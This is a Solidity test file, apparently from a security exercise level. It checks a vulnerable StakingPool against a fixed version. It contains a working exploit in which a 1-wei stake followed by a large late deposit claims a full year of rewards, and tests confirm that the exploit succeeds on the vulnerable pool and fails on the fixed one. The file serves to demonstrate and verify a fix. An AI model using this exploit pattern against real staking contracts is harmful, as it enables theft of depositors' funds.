// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;
import {StakingPool} from "../src/StakingPool.sol";
import {StakingPoolFixed} from "../src/StakingPoolFixed.sol";
interface Vm { function prank(address) external; function prank(address, address) external; function deal(address, uint256) external; function warp(uint256) external; function load(address, bytes32) external view returns (bytes32); }
Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
interface IS { function stake() external payable; function unstake(uint256) external; function claim() external; }
contract Level_T2_01_Test {
    address thief = address(0xBAD); address alice = address(0xA11CE);
    function _deploy(bool f) internal returns (IS s) { vm.warp(10 days); s = f ? IS(address(new StakingPoolFixed{value: 20 ether}())) : IS(address(new StakingPool{value: 20 ether}())); }
    function _exploit(IS s) internal { vm.deal(thief, 100 ether + 1); vm.prank(thief); s.stake{value: 1}(); vm.warp(10 days + 365 days); vm.prank(thief); s.stake{value: 100 ether}(); vm.prank(thief); s.claim(); }
    function test_exploitWorksOnVulnerable() public { IS s = _deploy(false); _exploit(s); require(thief.balance >= 10 ether - 1, "a year of rewards on a minute-old stake"); }
    function test_exploitFailsOnFixed() public { IS s = _deploy(true); _exploit(s); require(thief.balance < 1 ether, "rewards only for time actually staked"); }
    function _normal(IS s) internal { vm.deal(alice, 10 ether); vm.prank(alice); s.stake{value: 10 ether}(); vm.warp(10 days + 365 days); vm.prank(alice); s.claim(); require(alice.balance == 1 ether, "10% after a year"); vm.prank(alice); s.unstake(10 ether); require(alice.balance == 11 ether, "principal back"); }
    function test_normalUseVulnerable() public { _normal(_deploy(false)); }
    function test_normalUseFixed() public { _normal(_deploy(true)); }
}
